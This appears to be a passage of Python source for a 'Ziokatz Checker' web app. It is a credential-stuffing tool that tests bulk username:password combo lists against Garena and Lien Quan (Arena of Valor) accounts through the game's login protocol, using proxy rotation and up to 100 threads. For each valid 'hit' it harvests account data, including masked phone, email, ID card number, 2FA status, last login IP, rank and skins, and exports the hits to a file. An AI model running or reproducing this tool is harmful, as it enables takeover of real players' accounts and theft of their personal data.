                info["fb_link_time"] = fbp[2]
        if 18 in f and isinstance(f[18], bytes):
            s18 = _proto_decode(f[18])
            if 2 in s18:
                info["last_session_time"] = s18[2]
            if 3 in s18 and isinstance(s18[3], bytes):
                ipp = _proto_decode(s18[3])
                if 2 in ipp:
                    info["last_session_ip"] = ipp[2].decode("utf-8", errors="ignore") if isinstance(ipp[2], bytes) else str(ipp[2])
                if 3 in ipp:
                    info["last_session_country"] = ipp[3].decode("utf-8", errors="ignore") if isinstance(ipp[3], bytes) else str(ipp[3])
        return info
    except Exception:
        return {}


def _fetch_user_basic(sock, uid: int, session_key: bytes) -> dict:
    try:
        body = _pf_bytes(1, _pf_varint(1, 0) + _pf_varint(2, uid))
        hdr, resp = _send_cmd(sock, CMD_USER_BASIC_INFO_LIST_GET, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        if 1 not in fields or not isinstance(fields[1], bytes):
            return {}
        ud = _proto_decode(fields[1])
        info = {}
        if 3 in ud:
            info["username"] = ud[3].decode("utf-8", errors="ignore") if isinstance(ud[3], bytes) else str(ud[3])
        if 4 in ud:
            info["nickname"] = ud[4].decode("utf-8", errors="ignore") if isinstance(ud[4], bytes) else str(ud[4])
        return info
    except Exception:
        return {}


def _fetch_account_info(sock, session_key: bytes) -> dict:
    try:
        hdr, body = _send_cmd(sock, CMD_USER_ACCOUNT_INFO_GET, b"", session_key)
        if hdr.get(5, 0) != 0:
            return {}
        f = _proto_decode(body)
        return {
            "password_set": bool(f.get(4, 0)),
            "email_verified": bool(f.get(5, 0)),
            "account_secured": bool(f.get(6, 0)),
            "mobile_bound": bool(f.get(7, 0)),
        }
    except Exception:
        return {}


def _fetch_fb_info(sock, session_key: bytes) -> dict:
    try:
        hdr, resp = _send_cmd(sock, CMD_FB_USER_INFO_GET, _pf_str(1, ""), session_key)
        if hdr.get(5, 0) != 0:
            return {"fb_linked": False}
        fields = _proto_decode(resp)
        if 1 in fields and isinstance(fields[1], bytes):
            fb = _proto_decode(fields[1])
            if fb.get(4, 0):
                return {"fb_linked": True, "fb_uid": fb.get(4, 0)}
    except Exception:
        pass
    return {"fb_linked": False}


def _fetch_sso_key(sock, session_key: bytes) -> str:
    try:
        hdr, body = _send_cmd(sock, CMD_SSO_KEY_GET, b"", session_key)
        if hdr.get(5, 0) != 0:
            return ""
        f = _proto_decode(body)
        if 1 in f:
            return f[1].decode("utf-8", errors="ignore") if isinstance(f[1], bytes) else str(f[1])
    except Exception:
        pass
    return ""


def _fetch_oauth_token(sock, session_key: bytes, app_id: int, response_type: int = 2) -> dict:
    try:
        body = (
            _pf_varint(1, app_id) +
            _pf_str(2, "") +
            _pf_varint(3, response_type) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        f = _proto_decode(resp)
        out = {}
        if 1 in f:
            out["access_token"] = f[1].decode("utf-8", errors="ignore") if isinstance(f[1], bytes) else str(f[1])
        if 4 in f:
            out["open_id"] = f[4].decode("utf-8", errors="ignore") if isinstance(f[4], bytes) else str(f[4])
        return out
    except Exception:
        return {}


def _get_app_redirect_url(sock, session_key: bytes, redirect_uri: str) -> str:
    try:
        body = (
            _pf_varint(1, LIEN_QUAN_APP_ID) +
            _pf_str(2, redirect_uri) +
            _pf_varint(3, 1) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return ""
        f = _proto_decode(resp)
        if 2 in f:
            return f[2].decode("utf-8", errors="ignore") if isinstance(f[2], bytes) else str(f[2])
    except Exception:
        pass
    return ""


def _fetch_account_security(sso_key: str, proxy=None) -> dict:
    if not sso_key:
        return {}
    try:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        ua = "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Mobile Safari/537.36"
        r1 = sess.get(
            "https://sso.garena.com/api/universal/login",
            headers={"User-Agent": ua},
            params={"app_id": "10100", "sso_key": sso_key, "redirect_uri": "https://account.garena.com/"},
            verify=False, timeout=8, allow_redirects=False,
        )
        if r1.status_code != 200:
            return {}
        r2 = sess.get("https://account.garena.com/api/account/init", headers={"User-Agent": ua}, verify=False, timeout=8)
        if r2.status_code != 200:
            return {}
        data = r2.json()
        if "error" in data:
            return {}
        ui = data.get("user_info", {})
        phone = ui.get("mobile_no", "")
        cc = ui.get("country_code", "")
        return {
            "masked_phone": f"+{cc} {phone}" if (phone and phone.replace("*", "") and cc) else (phone if phone and phone.replace("*", "") else ""),
            "masked_email": ui.get("email", ""),
            "email_v": ui.get("email_v", 0),
            "idcard": ui.get("idcard", ""),
            "authenticator_enable": ui.get("authenticator_enable", 0),
            "two_step_verify": ui.get("two_step_verify_enable", 0),
            "fb_connected": bool(ui.get("is_fbconnect_enabled")),
            "acc_country": ui.get("acc_country") or "",
            "country": ui.get("country") or "",
            "country_code": ui.get("country_code") or "",
            "suspicious": 1 if ui.get("suspicious") else 0,
        }
    except Exception:
        return {}


def _fetch_weekly_profile(access_token: str, proxy=None) -> dict:
    if not access_token:
        return {}
    try:
        ua = "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Mobile Safari/537.36"
        resp = _requests.get(
            "https://weeklyreport.moba.garena.vn/api/profile",
            headers={"Access-Token": access_token, "Partition": "1011", "User-Agent": ua},
            verify=False, timeout=5, proxies=_get_http_proxies(proxy),
        )
        if resp.status_code == 200:
            data = resp.json()
            pi = data.get("player_info", {})
            rank_cfg = data.get("rank_config", {})
            rid = pi.get("rank")
            rank_name = (rank_cfg.get(str(rid)) or {}).get("name", "") if rid is not None else ""
            stars = 0
            for f in ("star", "stars", "rankStar", "rank_stars", "level", "rankLevel"):
                if pi.get(f):
                    try:
                        n = int(pi[f])
                        if n > 0:
                            stars = n
                            break
                    except Exception:
                        pass
            return {"name": pi.get("name", ""), "rank": rank_name or (str(rid) if rid else ""), "rank_stars": stars}
    except Exception:
        pass
    return {}


def _fetch_kientuong_player(sock, session_key: bytes, proxy=None) -> dict:
    try:
        body = (
            _pf_varint(1, LIEN_QUAN_APP_ID) +
            _pf_str(2, "https://kientuong.lienquan.garena.vn/auth/login/callback") +
            _pf_varint(3, 1) + _pf_str(4, "") + _pf_varint(5, 0) + _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        f = _proto_decode(resp)
        redirect = f[2].decode("utf-8", errors="ignore") if 2 in f else ""
        if not redirect:
            return {}
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        sess.get(redirect, allow_redirects=False, verify=False, timeout=5)
        if not sess.cookies:
            return {}
        r2 = sess.get("https://kientuong.lienquan.garena.vn/api/player/get", verify=False, timeout=5)
        if r2.status_code == 200:
            player = r2.json().get("player", {})
            reg_ts = player.get("registerTime")
            reg_str = _dt.datetime.fromtimestamp(reg_ts).strftime("%H:%M:%S %d-%m-%Y") if reg_ts else ""
            ban_payload = [
                player.get("banInfo"),
                {"isBan": player.get("isBan"), "banned": player.get("banned"), "endTime": player.get("endTime"), "unbanTime": player.get("unbanTime")},
            ]
            return {
                "level": player.get("level", 0),
                "register_time": reg_str,
                "banned": "YES" if _is_banned_info(ban_payload) else "NO",
            }
    except Exception:
        pass
    return {}


def _fetch_sale_skins(redirect_url: str, proxy=None) -> dict:
    if not redirect_url:
        return {}
    try:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        sess.get(redirect_url, allow_redirects=False, verify=False, timeout=6)
        if not sess.cookies:
            return {}
        gql = {
            "operationName": "getUser",
            "variables": {},
            "query": "query getUser { getUser { id name profile { ownedItemIdList cp } } }",
        }
        resp = sess.post("https://sale.lienquan.garena.vn/graphql", json=gql, verify=False, timeout=6)
        if resp.status_code == 200:
            user = (resp.json().get("data") or {}).get("getUser")
            if user:
                profile = user.get("profile") or {}
                owned = profile.get("ownedItemIdList") or []
                out = _classify_skins(owned)
                out["cp"] = profile.get("cp", 0)
                return out
    except Exception:
        pass
    return {}


def _http_login_garena(account: str, password: str, app_id: int = LIEN_QUAN_APP_ID, proxy=None, timeout: int = 12) -> dict:
    md5pw = hashlib.md5(password.encode("utf-8")).hexdigest()
    params = {
        "app_id": str(app_id),
        "account": account,
        "password": md5pw,
        "redirect_uri": "https://account.garena.com/",
        "format": "json",
        "id": str(int(time.time() * 1000)),
    }
    headers = {
        "User-Agent": "GarenaMSDK/5.12.1(SM-S918B ;Android 13;vi;vn;)",
        "Accept": "application/json",
    }
    try:
        resp = _requests.get(
            "https://sso.garena.com/api/login",
            params=params,
            headers=headers,
            timeout=timeout,
            verify=False,
            proxies=_get_http_proxies(proxy),
            allow_redirects=False,
        )
        if resp.status_code in (301, 302):
            loc = resp.headers.get("Location", "")
            m = re.search(r"access_token=([^&]+)", loc)
            if m:
                return {"access_token": m.group(1), "_method": "http"}
        if resp.status_code == 200:
            data = resp.json()
            if "access_token" in data:
                return {"access_token": data["access_token"], "_method": "http"}
            return {"error": data.get("error", "unknown")}
    except Exception as exc:
        return {"error": str(exc)}
    return {"error": "login_failed"}


def check_account_web(account: str, password: str, timeout: int = 10, fetch_info: bool = True, proxy=None) -> dict:
    _conn_sem.acquire()
    sock = None
    try:
        host_ip = _resolve_host_ip()
        sock = _connect_via_proxy(proxy, host_ip, PORT, timeout) if proxy else _make_fast_socket(timeout)
        if not proxy:
            sock.connect((host_ip, PORT))

        rand_key = os.urandom(16)
        sock.sendall(_build_frame(CMD_LOGIN_PREPARE, _build_login_prepare(account, rand_key)))
        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN_PREPARE, max_tries=5)
        res_code = hdr.get(5, 0)

        if res_code != 0:
            if res_code == 3:
                http_r = _http_login_garena(account, password, proxy=proxy, timeout=timeout)
                if "access_token" in http_r:
                    return {
                        "account": account,
                        "password": password,
                        "status": "HIT",
                        "tinh_trang": "Acc Trắng",
                        "note": "Login via HTTP SSO fallback",
                    }
            status_map = {
                1: ("INVALID", "Sai mật khẩu"),
                2: ("NOT_FOUND", "Tài khoản không tồn tại"),
                3: ("CAPTCHA", "Yêu cầu CAPTCHA / Rate limit"),
                4: ("BANNED", "Tài khoản bị khóa"),
                5: ("SEC_BANNED", "Khóa bảo mật"),
            }
            st, reason = status_map.get(res_code, ("MISS", f"PREPARE_RESULT={res_code}"))
            return {"account": account, "password": password, "status": st, "detail": reason}

        prep_reply = _proto_decode(body)
        reply_key = prep_reply.get(1, b"")
        reply_data = prep_reply.get(2, b"")
        if not reply_key or not reply_data:
            return {"account": account, "password": password, "status": "ERROR", "detail": "Empty LoginPrepareReply"}

        prep_data = _proto_decode(xtea_decrypt(reply_data, reply_key))
        salt = prep_data.get(1, b"").decode("utf-8", errors="ignore") if isinstance(prep_data.get(1), bytes) else str(prep_data.get(1, ""))
        verify_code = prep_data.get(2, b"").decode("utf-8", errors="ignore") if isinstance(prep_data.get(2), bytes) else str(prep_data.get(2, ""))

        login_body, xtea_key = _build_login(password, salt, verify_code)
        sock.sendall(_build_frame(CMD_LOGIN, login_body))
        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN, max_tries=5)
        if hdr.get(5, 0) != 0:
            return {"account": account, "password": password, "status": "INVALID", "detail": f"LOGIN_FAIL={hdr.get(5)}"}

        login_reply = _proto_decode(body)
        enc_reply = login_reply.get(1, b"")
        if not enc_reply:
            return {"account": account, "password": password, "status": "ERROR", "detail": "Empty LoginReply"}

        decoded = _proto_decode(xtea_decrypt(enc_reply, xtea_key))
        uid = decoded.get(1, 0)
        session_key = decoded.get(2, b"")
        if not uid:
            return {"account": account, "password": password, "status": "ERROR", "detail": "UID=0"}

        info = {
            "account": account,
            "password": password,
            "status": "HIT",
            "uid": uid,
            "shells": 0,
            "region": "VN",
            "country": "VIET NAM",
            "nickname": "",
            "aov_name": "",
            "aov_rank": "",
            "aov_rank_stars": 0,
            "aov_level": 0,
            "aov_reg_time": "",
            "aov_banned": "NO",
            "mobile_bound": False,
            "email_verified": False,
            "fb_linked": False,
            "password_set": False,
            "authenticator_enable": 0,
            "two_step_verify": 0,
            "idcard": "",
            "masked_phone": "",
            "masked_email": "",
            "aov_skins": {"total_skins": 0, "total_champs": 0, "ss": 0, "ss_list": [], "sss": 0, "sss_list": [], "anime": 0, "anime_list": [], "cp": 0},
        }

        if fetch_info and isinstance(session_key, bytes) and len(session_key) == 16:
            li = _fetch_login_info(sock, session_key)
            info["region"] = li.get("region", "") or "VN"
            info["shells"] = int(li.get("shells", 0) or 0)
            if li.get("last_login"):
                info["last_login"] = _dt.datetime.fromtimestamp(li["last_login"]).strftime("%Y-%m-%d %H:%M:%S")
            if li.get("created_time"):
                info["garena_created"] = _dt.datetime.fromtimestamp(li["created_time"]).strftime("%H:%M:%S %d-%m-%Y")
            if li.get("last_session_ip"):
                info["last_session_ip"] = li["last_session_ip"]

            basic = _fetch_user_basic(sock, uid, session_key)
            info["nickname"] = basic.get("nickname", "")

            acct = _fetch_account_info(sock, session_key)
            info.update(acct)

            fb = _fetch_fb_info(sock, session_key)
            info["fb_linked"] = fb.get("fb_linked", False)

            sso_key = _fetch_sso_key(sock, session_key)
            oauth = _fetch_oauth_token(sock, session_key, LIEN_QUAN_APP_ID)
            aov_token = oauth.get("access_token", "")
            sale_redirect = _get_app_redirect_url(sock, session_key, "https://sale.lienquan.garena.vn/login/callback")
            kt = _fetch_kientuong_player(sock, session_key, proxy=proxy) if aov_token else {}

            pool = _ensure_http_pool()
            futs = {}
            if sso_key:
                futs["sec"] = pool.submit(_fetch_account_security, sso_key, proxy)
            if aov_token:
                futs["weekly"] = pool.submit(_fetch_weekly_profile, aov_token, proxy)
            if sale_redirect:
                futs["skins"] = pool.submit(_fetch_sale_skins, sale_redirect, proxy)

            hr = {}
            for k, f in futs.items():
                try:
                    hr[k] = f.result(timeout=8)
                except Exception:
                    hr[k] = {}

            sec = hr.get("sec") or {}
            if sec:
                info["masked_phone"] = sec.get("masked_phone", "")
                info["masked_email"] = sec.get("masked_email", "")
                info["email_v"] = sec.get("email_v", 0)
                info["idcard"] = sec.get("idcard", "")
                info["authenticator_enable"] = sec.get("authenticator_enable", 0)
                info["two_step_verify"] = sec.get("two_step_verify", 0)
                if sec.get("fb_connected"):
                    info["fb_linked"] = True
                info["suspicious"] = int(sec.get("suspicious", 0) or 0)

            cc = (sec.get("country_code") or "").strip()
            acc_c = (sec.get("acc_country") or "").strip()
            c_init = (sec.get("country") or "").strip()
            for raw in (cc, acc_c, c_init, (info.get("region") or "").upper()):
                norm = _normalize_country(raw)
                if norm and norm != "UNKNOWN":
                    info["country"] = norm
                    break

            weekly = hr.get("weekly") or {}
            if weekly:
                info["aov_name"] = weekly.get("name", "")
                r_base = _translate_aov_rank(weekly.get("rank", ""))
                stars = int(weekly.get("rank_stars") or 0)
                info["aov_rank_stars"] = stars
                info["aov_rank"] = f"{r_base} ★{stars}" if (stars > 0 and r_base in ("Cao Thủ", "Chiến Tướng")) else r_base

            if kt:
                info["aov_level"] = kt.get("level", 0)
                info["aov_reg_time"] = kt.get("register_time", "")
                info["aov_banned"] = kt.get("banned", "NO")

            if hr.get("skins"):
                info["aov_skins"] = hr["skins"]

        info["tinh_trang"] = _derive_tinh_trang(info)
        return info

    except socket.timeout:
        with _HOST_IP_lock:
            _HOST_IP = None
        return {"account": account, "password": password, "status": "TIMEOUT", "detail": "Kết nối TCP quá thời gian (timeout)"}
    except Exception as exc:
        return {"account": account, "password": password, "status": "ERROR", "detail": str(exc)}
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass
        _conn_sem.release()


# ── Bulk Job Manager for Web UI ──────────────────────────────────────────────
_JOBS = {}
_JOBS_LOCK = threading.Lock()


class CheckJob:
    def __init__(self, combos, threads=10, timeout=10, proxies=None):
        self.id = str(uuid.uuid4())[:8]
        self.combos = combos
        self.total = len(combos)
        self.threads = max(1, min(100, int(threads)))
        self.timeout = max(3, min(30, int(timeout)))
        self.proxies = proxies or []
        self._p_idx = 0
        self._p_lock = threading.Lock()

        self.done = 0
        self.hits = 0
        self.die = 0
        self.err = 0
        self.white = 0
        self.running = True
        self.stop_requested = False
        self.started_at = time.time()
        self.results = []
        self._lock = threading.Lock()

    def next_proxy(self):
        if not self.proxies:
            return None
        with self._p_lock:
            p = self.proxies[self._p_idx % len(self.proxies)]
            self._p_idx += 1
            return p

    def snapshot(self):
        with self._lock:
            elapsed = max(1.0, time.time() - self.started_at)
            cpm = int(self.done / elapsed * 60)
            return {
                "job_id": self.id,
                "running": self.running,
                "total": self.total,
                "done": self.done,
                "hits": self.hits,
                "die": self.die,
                "err": self.err,
                "white": self.white,
                "cpm": cpm,
                "results": list(self.results),
            }


def _run_job(job: CheckJob):
    def worker(item):
        if job.stop_requested:
            return
        acc, pw = item
        proxy = job.next_proxy()
        res = check_account_web(acc, pw, timeout=job.timeout, fetch_info=True, proxy=proxy)
        with job._lock:
            job.done += 1
            st = res.get("status", "")
            if st == "HIT":
                job.hits += 1
                if res.get("tinh_trang") == "Acc Trắng":
                    job.white += 1
            elif st == "INVALID":
                job.die += 1
            else:
                job.err += 1
            job.results.append(res)

    try:
        with ThreadPoolExecutor(max_workers=job.threads) as ex:
            for item in job.combos:
                if job.stop_requested:
                    break
                ex.submit(worker, item)
    finally:
        job.running = False


# ── Flask Web App & Frontend ─────────────────────────────────────────────────
HTML_PAGE = """<!DOCTYPE html>
<html lang="vi">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>Ziokatz Checker — Web Edition</title>
<style>
  :root {
    --bg: #0b0f17;
    --panel: #131a26;
    --panel2: #1a2333;
    --border: #253248;
    --text: #e6edf7;
    --muted: #8b9bb4;
    --cyan: #22d3ee;
    --green: #22c55e;
    --red: #ef4444;
    --amber: #f59e0b;
    --purple: #a855f7;
  }
  * { box-sizing: border-box; font-family: Inter, system-ui, -apple-system, sans-serif; }
  body { margin: 0; background: var(--bg); color: var(--text); }
  .wrap { max-width: 1180px; margin: 0 auto; padding: 24px 16px 48px; }
  header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px; border-bottom: 1px solid var(--border); padding-bottom: 14px; }
  .brand { font-size: 20px; font-weight: 800; letter-spacing: 0.4px; color: var(--cyan); }
  .brand span { color: var(--purple); }
  .tabs { display: flex; gap: 8px; }
  .tab { background: var(--panel); border: 1px solid var(--border); color: var(--muted); padding: 8px 16px; border-radius: 8px; cursor: pointer; font-weight: 600; }
  .tab.active { background: var(--panel2); color: var(--text); border-color: var(--cyan); }
  .grid { display: grid; grid-template-columns: 380px 1fr; gap: 18px; }
  @media (max-width: 900px) { .grid { grid-template-columns: 1fr; } }
  .card { background: var(--panel); border: 1px solid var(--border); border-radius: 12px; padding: 16px; }
  label { display: block; font-size: 12px; color: var(--muted); margin: 10px 0 5px; font-weight: 600; }
  input, textarea, select { width: 100%; background: var(--bg); border: 1px solid var(--border); color: var(--text); border-radius: 8px; padding: 9px 11px; font-size: 13px; }
  textarea { min-height: 140px; resize: vertical; font-family: monospace; }
  .row2 { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
  .btns { display: flex; gap: 8px; margin-top: 14px; flex-wrap: wrap; }
  button.btn { border: none; border-radius: 8px; padding: 10px 14px; font-weight: 700; cursor: pointer; font-size: 13px; }
  .btn-primary { background: var(--cyan); color: #061018; }
  .btn-stop { background: var(--red); color: #fff; }
  .btn-ghost { background: var(--panel2); color: var(--text); border: 1px solid var(--border); }
  .stats { display: grid; grid-template-columns: repeat(5, 1fr); gap: 10px; margin-bottom: 14px; }
  @media (max-width: 700px) { .stats { grid-template-columns: repeat(2, 1fr); } }
  .stat { background: var(--panel2); border: 1px solid var(--border); border-radius: 10px; padding: 10px 12px; }
  .stat .k { font-size: 11px; color: var(--muted); }
  .stat .v { font-size: 18px; font-weight: 800; margin-top: 2px; }
  .bar-bg { height: 8px; background: var(--bg); border-radius: 99px; overflow: hidden; margin-bottom: 14px; }
  .bar-fill { height: 100%; width: 0%; background: linear-gradient(90deg, var(--cyan), var(--green)); transition: width 0.25s; }
  .filter-bar { display: flex; gap: 8px; margin-bottom: 12px; flex-wrap: wrap; align-items: center; }
  .list { display: flex; flex-direction: column; gap: 10px; max-height: 580px; overflow-y: auto; }
  .item { background: var(--panel2); border: 1px solid var(--border); border-radius: 10px; padding: 12px; font-size: 13px; }
  .item.hit { border-left: 4px solid var(--green); }
  .item.die { border-left: 4px solid var(--red); opacity: 0.82; }
  .item.err { border-left: 4px solid var(--amber); }
  .badge { display: inline-block; padding: 2px 8px; border-radius: 6px; font-size: 11px; font-weight: 700; margin-right: 6px; }
  .b-hit { background: rgba(34,197,94,0.16); color: var(--green); }
  .b-die { background: rgba(239,68,68,0.16); color: var(--red); }
  .b-err { background: rgba(245,158,11,0.16); color: var(--amber); }
  .meta { color: var(--muted); font-size: 12px; margin-top: 6px; line-height: 1.5; }
</style>
</head>
<body>
<div class="wrap">
  <header>
    <div class="brand">ZIOKATZ <span>CHECKER</span> · WEB</div>
    <div class="tabs">
      <button class="tab active" onclick="switchTab('bulk')">Check Combo / Hàng loạt</button>
      <button class="tab" onclick="switchTab('single')">Check 1 Tài khoản</button>
    </div>
  </header>

  <div class="grid">
    <div class="card">
      <div id="tab-bulk">
        <label>Danh sách Combo (mỗi dòng <code>user:pass</code> hoặc <code>user|pass</code>)</label>
        <textarea id="combos" placeholder="acc1:pass1&#10;acc2|pass2"></textarea>
      </div>

      <div id="tab-single" style="display:none;">
        <label>Tài khoản (Username / Email / SĐT / UID)</label>
        <input id="s-user" placeholder="nhap_tai_khoan" />
        <label>Mật khẩu</label>
        <input id="s-pass" type="password" placeholder="nhap_mat_khau" />
      </div>

      <div class="row2">
        <div>
          <label>Threads (1 - 100)</label>
          <input id="threads" type="number" value="10" min="1" max="100" />
        </div>
        <div>
          <label>Timeout (giây)</label>
          <input id="timeout" type="number" value="10" min="3" max="30" />
        </div>
      </div>

      <label>Proxy (tùy chọn, mỗi dòng <code>ip:port</code> hoặc <code>ip:port:user:pass</code>)</label>
      <textarea id="proxies" style="min-height:80px;" placeholder="Để trống nếu chạy kết nối trực tiếp"></textarea>

      <div class="btns">
        <button id="btn-start" class="btn btn-primary" onclick="startCheck()">Bắt đầu Check</button>
        <button id="btn-stop" class="btn btn-stop" onclick="stopCheck()" disabled>Dừng</button>
        <button class="btn btn-ghost" onclick="exportHits()">Xuất HIT (.txt)</button>
      </div>
    </div>

    <div class="card">
      <div class="stats">
        <div class="stat"><div class="k">TIẾN ĐỘ</div><div id="st-done" class="v">0/0</div></div>
        <div class="stat"><div class="k">HIT</div><div id="st-hit" class="v" style="color:var(--green)">0</div></div>
        <div class="stat"><div class="k">ACC TRẮNG</div><div id="st-white" class="v" style="color:var(--cyan)">0</div></div>
        <div class="stat"><div class="k">DIE</div><div id="st-die" class="v" style="color:var(--red)">0</div></div>
        <div class="stat"><div class="k">ERR / CPM</div><div id="st-err" class="v" style="color:var(--amber)">0 / 0</div></div>
      </div>
      <div class="bar-bg"><div id="bar" class="bar-fill"></div></div>

      <div class="filter-bar">
        <select id="filter" style="width:auto;" onchange="renderList()">
          <option value="ALL">Tất cả kết quả</option>
          <option value="HIT">Chỉ HIT</option>
          <option value="WHITE">Chỉ Acc Trắng</option>
          <option value="SKIN_HIGH">Có Skin SSS / SS / Anime</option>
          <option value="INVALID">Chỉ DIE</option>
          <option value="ERROR">Lỗi / Timeout / Khác</option>
        </select>
        <button class="btn btn-ghost" onclick="clearResults()">Xóa danh sách</button>
      </div>

      <div id="results" class="list"></div>
    </div>
  </div>
</div>

<script>
let mode = "bulk";
let jobId = null;
let pollTimer = null;
let allResults = [];

function switchTab(next) {
  mode = next;
  document.querySelectorAll(".tab").forEach((el, i) => {
    el.classList.toggle("active", (next === "bulk" && i === 0) || (next === "single" && i === 1));
  });
  document.getElementById("tab-bulk").style.display = next === "bulk" ? "block" : "none";
  document.getElementById("tab-single").style.display = next === "single" ? "block" : "none";
}

async function startCheck() {
  const timeout = parseInt(document.getElementById("timeout").value || "10", 10);
  const proxies = document.getElementById("proxies").value.split(/\\r?\\n/).map(s => s.trim()).filter(Boolean);

  if (mode === "single") {
    const user = document.getElementById("s-user").value.trim();
    const pass = document.getElementById("s-pass").value;
    if (!user || !pass) return alert("Nhập đủ tài khoản và mật khẩu.");
    document.getElementById("btn-start").disabled = true;
    try {
      const r = await fetch("/api/check-single", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({user, pass, timeout, proxy: proxies[0] || ""})
      });
      const data = await r.json();
      if (data.ok) {
        allResults.unshift(data.result);
        updateStats({
          done: 1, total: 1,
          hits: data.result.status === "HIT" ? 1 : 0,
          white: data.result.tinh_trang === "Acc Trắng" ? 1 : 0,
          die: data.result.status === "INVALID" ? 1 : 0,
          err: !["HIT", "INVALID"].includes(data.result.status) ? 1 : 0,
          cpm: 0
        });
        renderList();
      }
    } finally {
      document.getElementById("btn-start").disabled = false;
    }
    return;
  }

  const combos = document.getElementById("combos").value.split(/\\r?\\n/).map(s => s.trim()).filter(Boolean);
  const threads = parseInt(document.getElementById("threads").value || "10", 10);
  if (!combos.length) return alert("Nhập ít nhất 1 dòng combo.");

  const r = await fetch("/api/job/start", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({combos, threads, timeout, proxies})
  });
  const data = await r.json();
  if (!data.ok) return alert(data.error || "Không thể khởi tạo job.");

  jobId = data.job_id;
  allResults = [];
  document.getElementById("btn-start").disabled = true;
  document.getElementById("btn-stop").disabled = false;
  clearInterval(pollTimer);
  pollTimer = setInterval(pollJob, 600);
  pollJob();
}

async function stopCheck() {
  if (!jobId) return;
  await fetch(`/api/job/${jobId}/stop`, {method: "POST"});
  document.getElementById("btn-stop").disabled = true;
}

async function pollJob() {
  if (!jobId) return;
  const r = await fetch(`/api/job/${jobId}`);
  const data = await r.json();
  if (!data.ok) return;
  allResults = data.results || [];
  updateStats(data);
  renderList();
  if (!data.running) {
    clearInterval(pollTimer);
    document.getElementById("btn-start").disabled = false;
    document.getElementById("btn-stop").disabled = true;
  }
}

function updateStats(s) {
  document.getElementById("st-done").textContent = `${s.done}/${s.total}`;
  document.getElementById("st-hit").textContent = s.hits;
  document.getElementById("st-white").textContent = s.white;
  document.getElementById("st-die").textContent = s.die;
  document.getElementById("st-err").textContent = `${s.err} / ${s.cpm}`;
  const pct = s.total ? Math.min(100, Math.round(s.done * 100 / s.total)) : 0;
  document.getElementById("bar").style.width = `${pct}%`;
}

function renderList() {
  const f = document.getElementById("filter").value;
  const list = document.getElementById("results");
  const filtered = allResults.filter(item => {
    if (f === "ALL") return true;
    if (f === "HIT") return item.status === "HIT";
    if (f === "WHITE") return item.status === "HIT" && item.tinh_trang === "Acc Trắng";
    if (f === "SKIN_HIGH") {
      const sk = item.aov_skins || {};
      return (sk.sss || 0) > 0 || (sk.ss || 0) > 0 || (sk.anime || 0) > 0;
    }
    if (f === "INVALID") return item.status === "INVALID";
    return !["HIT", "INVALID"].includes(item.status);
  });

  list.innerHTML = filtered.map(r => {
    const isHit = r.status === "HIT";
    const isDie = r.status === "INVALID";
    const cls = isHit ? "hit" : (isDie ? "die" : "err");
    const bCls = isHit ? "b-hit" : (isDie ? "b-die" : "b-err");
    const sk = r.aov_skins || {};
    const extra = isHit
      ? `UID: <b>${r.uid || ""}</b> | LQ: <b>${r.aov_name || r.nickname || "N/A"}</b> | Rank: <b>${r.aov_rank || "N/A"}</b> | Sò: <b>${r.shells || 0}</b> | QH: <b>${sk.cp || 0}</b> | Skin: <b>${sk.total_skins || 0}</b> (SSS:${sk.sss || 0}, SS:${sk.ss || 0}, Anime:${sk.anime || 0}) | Quốc gia: <b>${r.country || ""}</b> | Trạng thái: <b>${r.tinh_trang || ""}</b>`
      : `Chi tiết: ${r.detail || r.status}`;
    return `<div class="item ${cls}">
      <div><span class="badge ${bCls}">${r.status}</span><code>${r.account}:${r.password}</code></div>
      <div class="meta">${extra}</div>
    </div>`;
  }).join("");
}

function clearResults() {
  allResults = [];
  renderList();
}

function exportHits() {
  const lines = allResults.filter(r => r.status === "HIT").map(r => {
    const sk = r.aov_skins || {};
    return `${r.account}:${r.password} | UID=${r.uid || ""} | LQ=${r.aov_name || ""} | Rank=${r.aov_rank || ""} | Sò=${r.shells || 0} | QH=${sk.cp || 0} | Skin=${sk.total_skins || 0} | ${r.tinh_trang || ""}`;
  });
  if (!lines.length) return alert("Chưa có kết quả HIT nào để xuất.");
  const blob = new Blob([lines.join("\\n")], {type: "text/plain;charset=utf-8"});
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url;
  a.download = "hits_lienquan.txt";
  a.click();
  URL.revokeObjectURL(url);
}
</script>
</body>
</html>
"""

app = Flask(__name__)


@app.get("/")
def index():
    return Response(HTML_PAGE, mimetype="text/html; charset=utf-8")


@app.post("/api/check-single")
def api_check_single():
    data = request.get_json(silent=True) or {}
    user = (data.get("user") or "").strip()
    password = data.get("pass") or ""
    timeout = int(data.get("timeout") or 10)
    proxy = parse_proxy_line(data.get("proxy") or "")
    if not user or not password:
